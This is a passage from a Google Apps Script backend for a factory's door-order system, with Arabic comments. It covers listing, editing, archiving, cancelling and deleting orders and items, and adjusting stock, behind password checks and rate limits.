        perfWait_(lockAR,15000);
        var shAR = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var rAR = findRow_(shAR, e.parameter.id);
        if (rAR < 0) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        shAR.getRange(rAR, COL_ARCHIVED).setValue(String(e.parameter.archived) === '1' ? 'Y' : 'N');
        if (String(e.parameter.archived) === '1') {
          shAR.getRange(rAR, COL_UPDATED).setValue(new Date());   // يوم الأرشفة اليدوية
          shAR.getRange(rAR, COL_ARCHIVED_AT).setValue(new Date());
        } else {
          shAR.getRange(rAR, COL_ARCHIVED_AT).setValue('');
          shAR.getRange(rAR, COL_DELETED_AT).setValue('');
          shAR.getRange(rAR, COL_DEL_PREV).setValue('');
        }
        return reply({ ok: true, id: e.parameter.id }, cb);
      } finally {
        try { lockAR.releaseLock(); } catch (eAR) {}
      }
    }

    if (action === 'list') {
      var isAdmin;
      if (e.parameter.phone) {
        // مستخدم عادي بيجيب طلباته هو برقم موبايله — مفيش كلمة سر، بس فيه حد
        // للمحاولات عشان حد ما يقعدش يجرّب أرقام واحد ورا التاني
        isAdmin = isAdminPwQuiet_(e.parameter.pw);
        if (!isAdmin && !rateOk_('listPhone', e.parameter.dev)) {
          return reply({ ok: false, error: RATE_MSG_ }, cb);
        }
      } else {
        // مفيش رقم موبايل = محاولة دخول شاشة المصنع؛ لازم تعدي بوابة الحماية من التخمين
        if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) return reply({ ok: false, error: adminPwError_() }, cb);
        isAdmin = true;
      }
      var phone = isAdmin ? '' : digitsOnly_((e.parameter.phone || ''));
      if (isAdmin) archiveMaintenance_();   // مسح الأرشيف اللي عدّى ٣٠ يوم + تصفية المسلَّم القديم — مرة في اليوم كحد أقصى
      var sh = sheet_(SHEET_ORDERS, HEAD_ORDERS);
      var rows = readOrderRows_(sh);   // بيتخطى أعمدة Message وPricing Terms التقيلة
      var out = [];

      for (var i = 0; i < rows.length; i++) {
        var rowPhone = digitsOnly_(rows[i][4] || '');

        // لو التطبيق بعت رقم، بنرجّع طلبات الرقم ده بس.
        // بنقارن بآخر ٩ أرقام عشان الصفر البادئ وكود الدولة ما يفرقوش.
        if (phone) {
          var a = phone.slice(-9), b = rowPhone.slice(-9);
          if (!a || a !== b) continue;
        }

        // فلترة الأرشيف — للمصنع بس (العميل بيشوف كل طلباته دايمًا مهما كانت مؤرشفة).
        // من غير ?archived=1: بيرجع النشط بس. مع ?archived=1: بيرجع المؤرشف بس.
        if (isAdmin) {
          var isArch = String(rows[i][COL_ARCHIVED - 1] || '') === 'Y';
          var wantArch = String(e.parameter.archived || '') === '1';
          if (isArch !== wantArch) continue;
        }

        out.push({
          id:     rows[i][0],
          date:   fmtDate_(rows[i][1]),
          dist:   rows[i][3],
          phone:  isAdmin ? String(rows[i][4] || '').replace(/^'/, '') : '',
          region: rows[i][5],
          qty:    rows[i][7],
          rods:   rows[i][8],
          total:  rows[i][9],
          status: rows[i][10],
          note:   rows[i][11],      // ملاحظة المصنع للموزع
          customer: rows[i][COL_CUSTOMER - 1] || '',
          customerPhone: isAdmin ? String(rows[i][COL_CUST_PHONE - 1] || '').replace(/^'/, '') : '',
          customerRegion: rows[i][COL_CUST_REGION - 1] || '',
          artCompletedAt: artDateMs_(rows[i][COL_ART_COMPLETED-1]),
          artPurgedAt: artDateMs_(rows[i][COL_ART_PURGED-1]),
          ordNote:  rows[i][COL_ORDNOTE  - 1] || '',
          replacesId: rows[i][COL_REPLACES - 1] || '',
          displayNo: rows[i][COL_DISPLAY_NO - 1] || '',
          editCount: rows[i][COL_EDIT_COUNT - 1] || 0,
          editedAt: fmtDate_(rows[i][COL_EDITED_AT - 1]),
          due: fmtDate_(rows[i][COL_DUE - 1]),   // ميعاد التسليم (فاضي للطلبات القديمة)
          // آخر تحديث للحالة — لما الطلب يتسلّم بيتأرشف أوتوماتيك في نفس اللحظة، فده هو «يوم الأرشفة» اللي بيتعرض في الأرشيف
          updated: isAdmin ? fmtDate_(rows[i][COL_UPDATED - 1]) : '',
          // ⚠️ علامة «الطلب ده اتعدّل وعنده نسخة جديدة» كانت بتتكتب في الشيت
          // وخلاص — عمرها ما رجعت للتطبيق. فالمصنع كان بيشوف الطلب القديم
          // والجديد جنب بعض في شاشته من غير أي تفسير، ومش عارف إن المفروض
          // يحذف القديم. دلوقتي بترجع وبتتعرض عليه صراحة.
          superseded: isAdmin ? String(rows[i][COL_SUPERSEDED - 1] || '') : '',
          archived: isAdmin ? (String(rows[i][COL_ARCHIVED - 1] || '') === 'Y') : undefined,
          deletedAt: isAdmin ? fmtDate_(rows[i][COL_DELETED_AT - 1]) : undefined,
          deletedAtMs: isAdmin ? (rows[i][COL_DELETED_AT - 1] ? new Date(rows[i][COL_DELETED_AT - 1]).getTime() : 0) : undefined,
          archivedAtMs: isAdmin ? (rows[i][COL_ARCHIVED_AT - 1] ? new Date(rows[i][COL_ARCHIVED_AT - 1]).getTime() : 0) : undefined,
          // المسح التلقائي يشمل اللي اتأرشف بعد تفعيله بس — المحذوف كله بعد التفعيل بطبيعته
          autoPurge: isAdmin ? (rows[i][COL_ARCHIVED_AT - 1] ? (new Date(rows[i][COL_ARCHIVED_AT - 1]).getTime() >= purgeStartMs_()) : false) : undefined
        });
      }
      if (phone && !isAdmin) return reply({ ok: true, orders: out, deleted: readDeleted327_(phone.slice(-9)) }, cb);
      return reply({ ok: true, orders: out }, cb);
    }

    // قايمة أصناف طلب واحد بالتفصيل — لشاشة المصنع بس (لعرض/تعديل التوفر ولتصدير PDF)
    if (action === 'orderItems') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var shOI = sheet_(SHEET_ITEMS, HEAD_ITEMS);
      // ⚠️ المعاينة وتصدير طلبات عميل كانوا بينادوا الأكشن ده مرة لكل طلب.
      // Apps Script بينفّذ نداءات نفس المستخدم واحد ورا التاني، فعميل عنده
      // ١٠ طلبات = ١٠ تنفيذات متسلسلة، كل واحد بيفتح الشيت من الأول.
      // دلوقتي ينفع تبعت أكتر من معرّف في نداء واحد (ids=a,b,c) ونرجّعهم
      // كلهم مع بعض من قراية واحدة.
      var idsParam = String(e.parameter.ids || '').trim();
      if (idsParam) {
        var wantOM = [];
        var partsOM = idsParam.split(',');
        for (var kOM = 0; kOM < partsOM.length; kOM++) {
          var oneOM = String(partsOM[kOM]).trim();
          if (oneOM && wantOM.indexOf(oneOM) < 0) wantOM.push(oneOM);
        }
        var mapOM = itemRowsForMany_(shOI, wantOM);
        var byIdOM = {};
        for (var nOM = 0; nOM < wantOM.length; nOM++) {
          byIdOM[wantOM[nOM]] = itemsFromRows_(mapOM[wantOM[nOM]].rows);
        }
        return reply({ ok: true, itemsById: byIdOM }, cb);
      }
      var idOI = String(e.parameter.id || '');
      return reply({ ok: true, items: itemsFromRows_(itemRowsFor_(shOI, idOI).rows) }, cb);
    }


    // تحديد صنف معيّن جوه طلب كـ"غير متاح" أو رجّعه "متاح" — بالـ idx (ترتيبه جوه الطلب، يبدأ من صفر)
    if (action === 'setItemAvail') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockIA = LockService.getScriptLock();
      try {
        perfWait_(lockIA,15000);
        var shIA = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        var idIA = String(e.parameter.id || '');
        var idxIA = Number(e.parameter.idx || 0);
        var lastIA = shIA.getLastRow();
        if (lastIA < 2) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var idsIA = shIA.getRange(2, 1, lastIA - 1, 1).getValues();
        var foundIA = -1, countIA = -1;
        for (var iIA = 0; iIA < idsIA.length; iIA++) {
          if (String(idsIA[iIA][0]) === idIA) {
            countIA++;
            if (countIA === idxIA) { foundIA = iIA + 2; break; }
          }
        }
        if (foundIA < 0) return reply({ ok: false, error: 'الصنف مش موجود' }, cb);
        var rowIA = shIA.getRange(foundIA, 1, 1, HEAD_ITEMS.length).getValues()[0];
        if (!itemMatches_(rowIA, e)) return reply({ ok: false, error: ITEM_MOVED_ERR_ }, cb);
        shIA.getRange(foundIA, COL_ITEM_AVAIL).setValue(String(e.parameter.avail) === '1' ? 'Y' : 'N');
        return reply({ ok: true }, cb);
      } finally {
        try { lockIA.releaseLock(); } catch (eIA) {}
      }
    }

    // تحديث الكمية المنتجة فعليًا لصنف معيّن جوه طلب (تتبّع الإنتاج الجزئي) — نفس منطق setItemAvail بالظبط
    // تعديل الكمية المطلوبة لصنف معيّن جوه طلب (يدوي من شاشة المصنع، من غير ما يفتح "طلب جديد")
    // بيحدّث سطر الصنف (الكمية + الإجمالي) وبعدين بيعيد حساب إجماليات الطلب كله (كمية/عيدان/مبلغ)
    // تعديل بيانات الطلب الأساسية (اسم صاحب الأوردر / التاريخ) — يدوي من شاشة المصنع، من غير ما تفتح "طلب جديد"
    if (action === 'setOrderMeta') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockOM = LockService.getScriptLock();
      try {
        perfWait_(lockOM,15000);
        var shOM = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var rOM = findRow_(shOM, e.parameter.id);
        if (rOM < 0) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        // قبل الكتابة: نحفظ القيم القديمة عشان نعرف التعديل غيّر حاجة فعلًا ولا حفظ بنفس القيم
        var oldCustOM = String(shOM.getRange(rOM, COL_CUSTOMER).getValue() || '');
        var oldRegOM = String(shOM.getRange(rOM, COL_CUST_REGION).getValue() || '');
        var oldDateRawOM = shOM.getRange(rOM, COL_DATE).getValue();
        // لو الخانة نص yyyy-MM-dd بنقارن النص زي ما هو (من غير تحويل توقيت)، وإلا نفرمت التاريخ
        var oldDateOM = (typeof oldDateRawOM === 'string' && /^\d{4}-\d{2}-\d{2}$/.test(oldDateRawOM.trim())) ? oldDateRawOM.trim() : fmtDate_(oldDateRawOM);
        var oldDueRawOM = shOM.getRange(rOM, COL_DUE).getValue();
        var oldDueOM = (typeof oldDueRawOM === 'string') ? oldDueRawOM.trim() : fmtDate_(oldDueRawOM);
        var metaChangedOM = false;
        if (e.parameter.customer !== undefined) {
          shOM.getRange(rOM, COL_CUSTOMER).setValue(sanitizeCell_(e.parameter.customer || ''));
          if (String(sanitizeCell_(e.parameter.customer || '')) !== oldCustOM) metaChangedOM = true;
        }
        if (e.parameter.customerRegion !== undefined) {
          shOM.getRange(rOM, COL_CUST_REGION).setValue(sanitizeCell_(e.parameter.customerRegion || ''));
          if (String(sanitizeCell_(e.parameter.customerRegion || '')) !== oldRegOM) metaChangedOM = true;
        }
        if (e.parameter.date) {
          // ⚠️ كان بيعمل new Date('2026-09-08T00:00:00') وبعدين يفرمته بتوقيت
          // القاهرة. لكن new Date على نص بيتقري **بتوقيت مشروع الأبس سكريبت**،
          // اللي مش بالضرورة توقيت القاهرة. لو توقيت المشروع مقدّم عن القاهرة
          // (مثلاً طوكيو) التاريخ كان بيرجع يوم لورا: المصنع يكتب ٨/٩ ويتخزّن ٧/٩.
          // التاريخ أصلًا جايلنا بالشكل الصح (yyyy-MM-dd)، فبنتأكد من شكله
          // وبنكتبه زي ما هو — من غير أي تحويل توقيت.
          var dTxtOM = String(e.parameter.date).trim();
          if (!/^\d{4}-\d{2}-\d{2}$/.test(dTxtOM)) {
            return reply({ ok: false, error: 'شكل التاريخ مش صحيح' }, cb);
          }
          var pOM = dTxtOM.split('-');
          var mOM = Number(pOM[1]), dayOM = Number(pOM[2]);
          if (mOM < 1 || mOM > 12 || dayOM < 1 || dayOM > 31) {
            return reply({ ok: false, error: 'شكل التاريخ مش صحيح' }, cb);
          }
          shOM.getRange(rOM, COL_DATE).setValue(dTxtOM);
          if (dTxtOM !== oldDateOM) metaChangedOM = true;
        }
        if (e.parameter.due !== undefined) {
          // ميعاد التسليم: فاضي = مسح الميعاد، غير كده لازم yyyy-MM-dd صحيح
          var dueTxtOM = String(e.parameter.due).trim();
          if (dueTxtOM !== '' && !cleanIsoDate_(dueTxtOM)) {
            return reply({ ok: false, error: 'شكل ميعاد التسليم مش صحيح' }, cb);
          }
          shOM.getRange(rOM, COL_DUE).setValue(dueTxtOM);
          if (dueTxtOM !== oldDueOM) metaChangedOM = true;
        }
        // تغيير فعلي في صاحب الأوردر / عنوان العميل / تاريخ الطلب / ميعاد التسليم = تعديل: العدّاد يزيد ١ (حفظ بنفس القيم ما يزوّدش)
        var bumpOM = metaChangedOM ? bumpEditCount_(e.parameter.id) : null;
        return reply({ ok: true, id: e.parameter.id,
          editCount: bumpOM ? bumpOM.editCount : undefined, displayNo: bumpOM ? bumpOM.displayNo : undefined,
          due: fmtDate_(shOM.getRange(rOM, COL_DUE).getValue()),
          customer: shOM.getRange(rOM, COL_CUSTOMER).getValue(),
          customerRegion: shOM.getRange(rOM, COL_CUST_REGION).getValue(),
          date: fmtDate_(shOM.getRange(rOM, COL_DATE).getValue()) }, cb);
      } finally {
        try { lockOM.releaseLock(); } catch (eOM) {}
      }
    }

    // ميعاد التسليم لمجموعة طلبات مرة واحدة (تحديد مواعيد الطلبات القديمة) — من شاشة المصنع.
    // payload = JSON: [{id:'...', due:'yyyy-MM-dd'}, ...] — الحد الأقصى ٤٠ في النداء.
    if (action === 'setDueBatch') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockDB = LockService.getScriptLock();
      try {
        perfWait_(lockDB,20000);
        var listDB = JSON.parse(String(e.parameter.payload || '[]'));
        if (!listDB || !listDB.length || listDB.length > 40) {
          return reply({ ok: false, error: 'عدد الطلبات غير مسموح' }, cb);
        }
        var shDB = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var lastDB = shDB.getLastRow();
        var idsDB = lastDB > 1 ? shDB.getRange(2, 1, lastDB - 1, 1).getValues() : [];
        var rowOf = {};
        for (var iDB = 0; iDB < idsDB.length; iDB++) rowOf[String(idsDB[iDB][0])] = iDB + 2;
        var doneDB = 0;
        for (var jDB = 0; jDB < listDB.length; jDB++) {
          var dueDB = cleanIsoDate_(listDB[jDB].due);
          var rDB = rowOf[String(listDB[jDB].id)];
          if (!dueDB || !rDB) continue;
          shDB.getRange(rDB, COL_DUE).setValue(dueDB);
          doneDB++;
        }
        return reply({ ok: true, saved: doneDB }, cb);
      } finally {
        try { lockDB.releaseLock(); } catch (eDB) {}
      }
    }

    if (action === 'setItemQty') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockIQ = LockService.getScriptLock();
      try {
        perfWait_(lockIQ,15000);
        var shIQ = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        var idIQ = String(e.parameter.id || '');
        var idxIQ = Number(e.parameter.idx || 0);
        var newQtyIQ = Number(e.parameter.qty);
        if (!newQtyIQ || newQtyIQ < 1) return reply({ ok: false, error: 'الكمية لازم تكون رقم أكبر من صفر' }, cb);
        var lastIQ = shIQ.getLastRow();
        if (lastIQ < 2) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var idsIQ = shIQ.getRange(2, 1, lastIQ - 1, 1).getValues();
        var foundIQ = -1, countIQ = -1;
        for (var iIQ = 0; iIQ < idsIQ.length; iIQ++) {
          if (String(idsIQ[iIQ][0]) === idIQ) {
            countIQ++;
            if (countIQ === idxIQ) { foundIQ = iIQ + 2; break; }
          }
        }
        if (foundIQ < 0) return reply({ ok: false, error: 'الصنف مش موجود' }, cb);
        // ⚠️ كان بيقرا خانتين بنداءين، وبيكتب تلات خانات بتلات نداءات، وبيقرا
        // الصف تاني في stockItemFromRow_ — ٦ نداءات لـ Sheets على تعديل كمية
        // واحدة. دلوقتي: قراية واحدة للصف كله، وكتابة واحدة للمدى ١١..١٩.
        var rowRngIQ = shIQ.getRange(foundIQ, 1, 1, HEAD_ITEMS.length);
        var rowIQ = rowRngIQ.getValues()[0];
        if (!itemMatches_(rowIQ, e)) return reply({ ok: false, error: ITEM_MOVED_ERR_ }, cb);
        var unitPriceIQ = Number(rowIQ[11]) || 0;                      // عمود Unit Price
        var producedIQ = Number(rowIQ[COL_ITEM_PRODUCED - 1]) || 0;
        if (producedIQ > newQtyIQ) producedIQ = newQtyIQ;   // ميفضلش "جاهز" أكبر من "مطلوب" بعد التعديل

        // ⚠️ باج كان هنا: الكمية بتتغيّر والرصيد ما بيتعدّلش خالص. يعني لو المصنع
        // عدّل صنف من 5 أبواب لـ 2، التلاتة الباقيين بيفضلوا مخصومين من المخزن
        // للأبد (الرصيد يبان أقل من الحقيقة). والعكس لو زوّد الكمية.
        // بنعدّل الرصيد بالفرق: القديم ناقص الجديد.
        var stkIQ = stockItemFromValues_(rowIQ);
        if (stkIQ && orderStatus_(idIQ) !== 'Delivered') {
          var diffIQ = stkIQ.qty - newQtyIQ;          // موجب = نرجّع للمخزن، سالب = نخصم زيادة
          if (diffIQ) adjustStockForItems_([{ kind:'door', code:stkIQ.code, w:stkIQ.w, qty:Math.abs(diffIQ) }],
                                           diffIQ > 0 ? +1 : -1);
        }

        var qtyChangedIQ = (Number(rowIQ[10]) || 0) !== newQtyIQ;
        rowIQ[10] = newQtyIQ;                              // Qty
        rowIQ[12] = unitPriceIQ * newQtyIQ;                // Line Total
        rowIQ[COL_ITEM_PRODUCED - 1] = producedIQ;
        var receivedIQ = Math.min(newQtyIQ, Number(rowIQ[COL_ITEM_RECEIVED - 1]) || 0);   // المستلم كمان مايزيدش عن المطلوب
        rowIQ[COL_ITEM_RECEIVED - 1] = receivedIQ;
        rowRngIQ.setValues([rowIQ]);
        var cutIQ = syncCutRows_(shIQ, idIQ);   // كمية بند القص تمشي مع كمية الباب
        var totalsIQ = recomputeOrderTotals_(idIQ);
        var bumpIQ = qtyChangedIQ ? bumpEditCount_(idIQ) : null;
        return reply({ ok: true, qty: newQtyIQ, produced: producedIQ, received: receivedIQ, totals: totalsIQ,
                       cutChanged: cutIQ > 0,
                       editCount: bumpIQ ? bumpIQ.editCount : undefined, displayNo: bumpIQ ? bumpIQ.displayNo : undefined }, cb);
      } finally {
        try { lockIQ.releaseLock(); } catch (eIQ) {}
      }
    }

    // حذف صنف واحد بس من طلب (يدوي من شاشة المصنع) وإعادة حساب إجماليات الطلب
    if (action === 'deleteOrderItem') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockDI = LockService.getScriptLock();
      try {
        perfWait_(lockDI,15000);
        var shDI = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        var idDI = String(e.parameter.id || '');
        var idxDI = Number(e.parameter.idx || 0);
        var lastDI = shDI.getLastRow();
        if (lastDI < 2) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var idsDI = shDI.getRange(2, 1, lastDI - 1, 1).getValues();
        var foundDI = -1, countDI = -1;
        for (var iDI = 0; iDI < idsDI.length; iDI++) {
          if (String(idsDI[iDI][0]) === idDI) {
            countDI++;
            if (countDI === idxDI) { foundDI = iDI + 2; break; }
          }
        }
        if (foundDI < 0) return reply({ ok: false, error: 'الصنف مش موجود' }, cb);
        var rowDI = shDI.getRange(foundDI, 1, 1, HEAD_ITEMS.length).getValues()[0];
        if (!itemMatches_(rowDI, e)) return reply({ ok: false, error: ITEM_MOVED_ERR_ }, cb);

        // ⚠️ باج كان هنا: الصنف بيتحذف والرصيد ما بيرجعش. يعني حذف صنف فيه 5 أبواب
        // كان بيسيبهم مخصومين من المخزن للأبد. بنرجّعهم قبل ما نمسح الصف.
        // (زي حذف الطلب كله بالظبط — المُسلَّم فعليًا ميترجّعش رصيده)
        var stkDI = stockItemFromRow_(shDI, foundDI);
        if (stkDI && orderStatus_(idDI) !== 'Delivered') adjustStockForItems_([stkDI], +1);

        shDI.deleteRow(foundDI);
        var cutDI = syncCutRows_(shDI, idDI);   // بند القص يتشال/ينقص مع الباب
        var totalsDI = recomputeOrderTotals_(idDI);
        var bumpDI = bumpEditCount_(idDI);
        return reply({ ok: true, totals: totalsDI, cutChanged: cutDI > 0,
                       editCount: bumpDI ? bumpDI.editCount : undefined, displayNo: bumpDI ? bumpDI.displayNo : undefined }, cb);
      } finally {
        try { lockDI.releaseLock(); } catch (eDI) {}
      }
    }

    if (action === 'setItemProduced') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockIP = LockService.getScriptLock();
      try {
        perfWait_(lockIP,15000);
        var shIP = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        var idIP = String(e.parameter.id || '');
        var idxIP = Number(e.parameter.idx || 0);
        var lastIP = shIP.getLastRow();
        if (lastIP < 2) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var idsIP = shIP.getRange(2, 1, lastIP - 1, 1).getValues();
        var foundIP = -1, countIP = -1;
        for (var iIP = 0; iIP < idsIP.length; iIP++) {
          if (String(idsIP[iIP][0]) === idIP) {
            countIP++;
            if (countIP === idxIP) { foundIP = iIP + 2; break; }
          }
        }
        if (foundIP < 0) return reply({ ok: false, error: 'الصنف مش موجود' }, cb);
        var rowIP = shIP.getRange(foundIP, 1, 1, HEAD_ITEMS.length).getValues()[0];
        if (!itemMatches_(rowIP, e)) return reply({ ok: false, error: ITEM_MOVED_ERR_ }, cb);
        var qtyIP = Number(rowIP[10]) || 0;   // عمود Qty
        var producedIP = Math.max(0, Math.min(qtyIP, Number(e.parameter.produced) || 0));  // من صفر لحد الكمية المطلوبة، مش أكتر ولا أقل
        shIP.getRange(foundIP, COL_ITEM_PRODUCED).setValue(producedIP);
        return reply({ ok: true, produced: producedIP }, cb);
      } finally {
        try { lockIP.releaseLock(); } catch (eIP) {}
      }
    }




    // تسجيل الكمية اللي العميل استلمها فعلًا من صنف (من صفر لحد الكمية المطلوبة).
    // مستقل عن «الجاهز»: الجاهز = اتصنّع، المستلم = خرج للعميل. التقارير بتحسب على المتبقي.
    if (action === 'setItemReceived') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockIR = LockService.getScriptLock();
      try {
        perfWait_(lockIR,15000);
        var shIR = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        var idIR = String(e.parameter.id || '');
        var idxIR = Number(e.parameter.idx || 0);
        var lastIR = shIR.getLastRow();
        if (lastIR < 2) return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        var idsIR = shIR.getRange(2, 1, lastIR - 1, 1).getValues();
        var foundIR = -1, countIR = -1;
        for (var iIR = 0; iIR < idsIR.length; iIR++) {
          if (String(idsIR[iIR][0]) === idIR) {
            countIR++;
            if (countIR === idxIR) { foundIR = iIR + 2; break; }
          }
        }
        if (foundIR < 0) return reply({ ok: false, error: 'الصنف مش موجود' }, cb);
        var rowIR = shIR.getRange(foundIR, 1, 1, HEAD_ITEMS.length).getValues()[0];
        if (!itemMatches_(rowIR, e)) return reply({ ok: false, error: ITEM_MOVED_ERR_ }, cb);
        var qtyIR = Number(rowIR[10]) || 0;   // عمود Qty
        var receivedIR = Math.max(0, Math.min(qtyIR, Math.round(Number(e.parameter.received) || 0)));
        shIR.getRange(foundIR, COL_ITEM_RECEIVED).setValue(receivedIR);
        return reply({ ok: true, received: receivedIR }, cb);
      } finally {
        try { lockIR.releaseLock(); } catch (eIR) {}
      }
    }


    // إلغاء طلب (بيتنادى لوحده لما العميل أو المصنع يعدّل طلب — الطلب القديم يتحذف تلقائي وطلب جديد يتعمل)
    // من غير كلمة سر المصنع عشان الموزع العادي يقدر يعدّل طلبه هو من غير دخول شاشة المصنع،
    // لكن لازم يبعت نفس رقم موبايل صاحب الطلب — عشان حد تاني ميقدرش يلغي طلب مش بتاعه بمجرد ما يعرف رقمه
    if (action === 'cancelOrder') {
      var lockCO = LockService.getScriptLock();
      try {
        perfWait_(lockCO,15000);
        var shCO = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var rCO = findRow_(shCO, e.parameter.id);
        if (rCO < 0) {
          // السطر الملخّص مش موجود — يا إما اتمسح خلاص، يا إما نداء إلغاء سابق
          // وقف في نصه وساب سطور الأصناف يتيمة في الشيت. بننضّفها هنا (سطور
          // مالهاش طلب أصلاً، ومفيش حاجة تتفتح عليها) والرد زي ما هو.
          clearItemRows_(sheet_(SHEET_ITEMS, HEAD_ITEMS), e.parameter.id);
          return reply({ ok: false, error: 'الطلب مش موجود' }, cb);
        }

        var isAdminCO = isAdminPwQuiet_(e.parameter.pw);   // المستخدم العادي بيلغي طلبه برقم موبايله، مش بكلمة سر
        if (!isAdminCO && !rateOk_('cancelOrder', e.parameter.dev)) {
          return reply({ ok: false, error: RATE_MSG_ }, cb);
        }
        if (!isAdminCO) {
          var ownerPhoneCO = digitsOnly_(shCO.getRange(rCO, COL_PHONE).getValue() || '');   // digitsOnly_ بتشيل الفاصلة العليا كمان
          var reqPhoneCO = digitsOnly_(e.parameter.phone || '');
          if (!reqPhoneCO || reqPhoneCO.slice(-9) !== ownerPhoneCO.slice(-9)) {
            return reply({ ok: false, error: 'مش مسموح تلغي الطلب ده' }, cb);
          }
        }

        // المصنع (بكلمة السر) يقدر يمسح الطلب القديم مهما كانت حالته — هو اللي بيعدّل بنفسه.
        // الموزع العادي (من غير كلمة سر) لسه ممنوع يلغي طلب دخل التنفيذ فعليًا — بدل ما نسيبه
        // كإنه طلب عادي، بنحط عليه علامة واضحة في العمود الأخير + نلوّن السطر عشان المصنع
        // ياخد باله وهو بيراجع الشيت إن ده طلب قديم اتعدّله موزع وعنده نسخة جديدة، ويحذفه بنفسه.
        var stCO = String(shCO.getRange(rCO, COL_STATUS).getValue() || '');
        if (!isAdminCO && (stCO === 'In Progress' || stCO === 'Ready' || stCO === 'Delivered')) {
          var newIdCO = String(e.parameter.newId || '');
          var markCO = '⚠️ الطلب ده اتعدّل — بدّله الطلب رقم #' + (newIdCO || '؟') + ' — من فضلك احذف السطر ده يدويًا';
          shCO.getRange(rCO, COL_SUPERSEDED).setValue(markCO);
          shCO.getRange(rCO, 1, 1, HEAD_ORDERS.length).setBackground('#FFF3CD');
          return reply({ ok: false, error: 'الطلب دخل التنفيذ في المصنع، اتحطت عليه علامة "معدّل" عشان يتحذف يدويًا', marked: true }, cb);
        }
        shCO.deleteRow(rCO);
        // المُسلَّم فعليًا ميترجّعش رصيده. والملغي رصيده رجع خلاص وقت ما اتلغى
        // (setStatus بيرجّعه) — فلو رجّعناه تاني هنا الرصيد هيزيد على الحقيقة
        // والمصنع يبيع حاجة مش موجودة.
        if (stCO !== 'Delivered' && stCO !== 'Cancelled') restoreStockForOrderId_(e.parameter.id);
        var shICO = sheet_(SHEET_ITEMS, HEAD_ITEMS);
        clearItemRows_(shICO, e.parameter.id);
        return reply({ ok: true, id: e.parameter.id }, cb);
      } finally {
        try { lockCO.releaseLock(); } catch (eCO) {}
      }
    }

    // حذف طلب بالكامل (السطر الملخّص + كل سطور أصنافه) — من شاشة المصنع
    if (action === 'deleteOrder') {
      if (!checkAdminPw_(e.parameter.pw, e.parameter.dev)) {
        return reply({ ok: false, error: adminPwError_() }, cb);
      }
      var lockDO = LockService.getScriptLock();
      try {
        perfWait_(lockDO,15000);
        var shDO = sheet_(SHEET_ORDERS, HEAD_ORDERS);
        var rDO = findRow_(shDO, e.parameter.id);
        // ⚠️ باج كان بيخلّي الحذف "يعلّق" والسطور تفضل في الشيت:
        // الحذف بيمسح السطر الملخّص الأول وبعدين سطور الأصناف. لو النداء وقف في
        // النص (مهلة جوجل، النت قطع، الموزع قفل الشاشة) بيبقى السطر الملخّص
        // اتمسح وسطور الأصناف فاضلة. أول ما المصنع يضغط حذف تاني كان الرد
        // "الطلب مش موجود" — يعني سطور الأصناف تفضل في الشيت للأبد، والسطر
        // في الشاشة ما بيختفيش (التطبيق بيشيله بس لما الرد يبقى ok).
        // دلوقتي الحذف بقى *مُعاد التنفيذ بأمان*: السطر الملخّص مش موجود؟
        // يبقى اتمسح قبل كده (ورصيده رجع قبل كده) — نكمّل تنظيف الأصناف ونرد ok.
        var stDO = rDO > 0 ? String(shDO.getRange(rDO, COL_STATUS).getValue() || '') : '';
        var phDO = rDO > 0 ? String(shDO.getRange(rDO, COL_PHONE).getValue() || '') : '';
        if (rDO > 0) {
          // v377: «حذف» من شاشة المصنع بقى نقل لأرشيف المحذوف — الطلب وأصنافه
          // بيفضلوا في الشيت ٣٠ يوم ويتسترجعوا بزرار «استرجاع»، وبعدها المسح
          // التلقائي (purgeOldArchived_) بيمسحهم نهائي. النداء لسه مُعاد التنفيذ
          // بأمان: طلب متعلّم محذوف قبل كده بيرد ok من غير ما يعمل حاجة تانية.
          var alreadyDel = String(shDO.getRange(rDO, COL_DELETED_AT).getValue() || '') !== '';
          if (alreadyDel) return reply({ ok: true, id: e.parameter.id, already: true, archived: true }, cb);
          var nowDO = new Date();
          shDO.getRange(rDO, COL_ARCHIVED).setValue('Y');
          shDO.getRange(rDO, COL_ARCHIVED_AT).setValue(nowDO);
          shDO.getRange(rDO, COL_DELETED_AT).setValue(nowDO);
          shDO.getRange(rDO, COL_DEL_PREV).setValue(stDO);
          recordDeleted327_([[e.parameter.id, phDO]]);   // عشان يتشال من «تابع طلبك» عند الموزّع
          // زي cancelOrder: المسلَّم مالوش رصيد يرجع، والملغي رصيده رجع قبل كده
          if (stDO !== 'Delivered' && stDO !== 'Cancelled') restoreStockForOrderId_(e.parameter.id);
          return reply({ ok: true, id: e.parameter.id, archived: true }, cb);
        }
